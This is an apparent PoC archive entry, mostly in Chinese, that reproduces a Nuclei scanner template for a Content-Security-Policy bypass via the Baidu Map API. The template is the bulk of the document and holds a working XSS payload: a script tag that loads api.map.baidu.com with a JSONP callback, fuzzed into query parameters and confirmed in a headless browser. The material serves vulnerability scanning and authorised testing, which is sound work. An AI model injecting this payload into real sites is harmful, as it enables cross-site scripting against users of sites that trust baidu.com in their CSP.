---
title: 'baidu-map-api-csp-bypass: Content-Security-Policy Bypass - Baidu Map API'
cve: ''
severity: 中危
type: ''
vendor: 百度
product: baidu-map-api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/baidu-map-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/XrmTXlLe9ACzraw8bt-z_InZmR-DDJQjGD8IIBWdaQkRm_D7sNze6uB4SvgrL4CKR1R6q8KlUKBADa5Z8EBQ8ok457dIHyHRHxCjUT6ynH3xVzEDDpbDE2hK2w
references:
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-baidu-passport_26655
- https://feedly.com/cve/CVE-2024-9193
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/baidu-passport-csp-bypass.yaml
---

# baidu-map-api-csp-bypass: Content-Security-Policy Bypass - Baidu Map API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XrmTXlLe9ACzraw8bt-z_InZmR-DDJQjGD8IIBWdaQkRm_D7sNze6uB4SvgrL4CKR1R6q8KlUKBADa5Z8EBQ8ok457dIHyHRHxCjUT6ynH3xVzEDDpbDE2hK2w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：baidu-map-api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: baidu-map-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Baidu Map API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,baidu-map-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "baidu.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: baidu_map_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.map.baidu.com/api?v=2.0&ak=&s=1&callback=alert(document.domain)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "baidu_map_api_csp_xss == true"
# digest: 4a0a004730450220172c63bc0581e60d45460720e2fafd985d9fa58dfb7c974ffe337c25db0fea0f022100e5f7c28bc8cd72045ed11d08037ebe8046c8ee5d82ac3ec89a5f2c02bb7121de:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_baidu-map-api-csp-bypass-content-security-policy-bypass-baidu-map-api.yaml`](../../pocs/2025/2025_baidu-map-api-csp-bypass-content-security-policy-bypass-baidu-map-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/baidu-map-api-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-baidu-passport_26655
- https://feedly.com/cve/CVE-2024-9193
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/baidu-passport-csp-bypass.yaml
